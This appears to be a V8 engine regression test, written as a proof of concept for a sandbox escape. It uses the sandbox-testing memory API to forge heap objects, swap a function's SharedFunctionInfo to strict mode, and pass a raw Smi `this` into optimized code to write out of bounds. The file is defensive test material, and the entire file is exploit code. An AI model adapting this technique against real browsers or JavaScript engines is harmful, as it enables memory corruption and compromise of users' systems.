// Copyright 2026 the V8 project authors. All rights reserved.
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

// MODULE
// Flags: --sandbox-testing --allow-natives-syntax

// Same-representation StoreOp(TaggedPointer, Parameter(0)) forwarded into
// LoadOp(TaggedPointer) (`targetArr.elements`): sloppy `this` has static
// NodeType::kJSReceiver (eliding CheckHeapObject), while swapping SFI to strict
// passes an uncaged positive Smi `this` (0x7ffffffe) in Parameter(0).

export let targetArr = [1.1, 2.2];
const keepExport = () => targetArr;

function makeTemplate(obj) {
  const o = {};
  o.in0 = 1;
  o.in1 = 1;
  o.in2 = 1;
  o.in3 = 1;
  o.outObj = obj;
  return o;
}

const dummyA = {a: 1};
const dummyB = {b: 2};
const template = makeTemplate(dummyA);
makeTemplate(dummyB);

Object.defineProperty(globalThis, 'gKeepExport', {value: keepExport});
Object.defineProperty(globalThis, 'gTemplate', {value: template});
Object.defineProperty(globalThis, 'gDummyA', {value: dummyA});
Object.defineProperty(globalThis, 'gDummyB', {value: dummyB});

import(import.meta.url).then(
    new Function('ns', `
  const kFuncNoProtoType =
      Sandbox.getInstanceTypeIdFor('JS_FUNCTION_WITHOUT_PROTOTYPE_TYPE');
  const kContextOffset = Sandbox.getFieldOffset(kFuncNoProtoType, 'context');
  const kFuncType = Sandbox.getInstanceTypeIdFor('JS_FUNCTION_TYPE');
  const kSFIOffset = Sandbox.getFieldOffset(kFuncType, 'shared_function_info');
  const kSourceTextModuleType =
      Sandbox.getInstanceTypeIdFor('SOURCE_TEXT_MODULE_TYPE');
  const kRegularExportsOffset =
      Sandbox.getFieldOffset(kSourceTextModuleType, 'regular_exports');
  const kFixedArrayType = Sandbox.getInstanceTypeIdFor('FIXED_ARRAY_TYPE');
  const kFixedArrayObjectsOffset =
      Sandbox.getFieldOffset(kFixedArrayType, 'objects');
  const kJSArrayType = Sandbox.getInstanceTypeIdFor('JS_ARRAY_TYPE');
  const kElementsOffset = Sandbox.getFieldOffset(kJSArrayType, 'elements');
  const kModuleContextType =
      Sandbox.getInstanceTypeIdFor('MODULE_CONTEXT_TYPE');
  const kCtxElementsOffset =
      Sandbox.getFieldOffset(kModuleContextType, 'elements');

  const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
  const readPtr = (addr) => memory.getUint32(addr, true) - 1;

  const moduleCtx = readPtr(Sandbox.getAddressOf(gKeepExport) + kContextOffset);
  let moduleAddr = 0;
  for (let off = kCtxElementsOffset; off <= kCtxElementsOffset + 16; off += 4) {
    const cand = readPtr(moduleCtx + off);
    if (cand > 0 &&
        Sandbox.getInstanceTypeIdOfObjectAt(cand) === kSourceTextModuleType) {
      moduleAddr = cand;
      break;
    }
  }
  const regularExports = readPtr(moduleAddr + kRegularExportsOffset);
  const cellAddr = readPtr(regularExports + kFixedArrayObjectsOffset);
  const cellMap = memory.getUint32(cellAddr, true);
  const templateMap = memory.getUint32(Sandbox.getAddressOf(gTemplate), true);

  const box = [gTemplate];
  const boxElems = readPtr(Sandbox.getAddressOf(box) + kElementsOffset);
  memory.setUint32(boxElems + kFixedArrayObjectsOffset, cellAddr | 1, true);
  Object.defineProperty(globalThis, 'gCell', {value: box[0]});

  function storeOutObj(x, val) {
    x.outObj = val;
  }
  function writeElem(a, idx) {
    a[idx] = 1.5;
  }
  function strictCarrier(idx, run) {
    'use strict';
  }
  function trigger(idx, run) {
    if (!run) return;
    let x = gTemplate;
    let next = gTemplate;
    for (let i = 0; i < 4; i++) {
      x = next;
      next = gCell;
    }
    storeOutObj(x, this);
    writeElem(ns.targetArr, idx);
  }

  %PrepareFunctionForOptimization(storeOutObj);
  %PrepareFunctionForOptimization(writeElem);
  %PrepareFunctionForOptimization(trigger);
  for (let i = 0; i < 10; i++) {
    storeOutObj(gTemplate, (i & 1) ? gDummyA : gDummyB);
    writeElem(ns.targetArr, 0);
  }
  const savedElems = Sandbox.readObjectField(ns.targetArr, 'elements');
  memory.setUint32(cellAddr, templateMap, true);
  for (let i = 0; i < 5; i++) {
    trigger.call((i & 1) ? gDummyA : gDummyB, 0, true);
    Sandbox.corruptObjectField(ns.targetArr, 'elements', savedElems);
  }
  memory.setUint32(cellAddr, cellMap, true);
  %OptimizeFunctionOnNextCall(trigger);
  trigger.call(gDummyA, 0, false);

  memory.setUint32(cellAddr, templateMap, true);
  Sandbox.corruptObjectField(ns.targetArr, 'length', 0x7ffffffe);
  const strictSfi =
      memory.getUint32(Sandbox.getAddressOf(strictCarrier) + kSFIOffset, true);
  memory.setUint32(
      Sandbox.getAddressOf(trigger) + kSFIOffset, strictSfi, true);
  trigger.call(0x3fffffff, 0x20000000, true);
`));
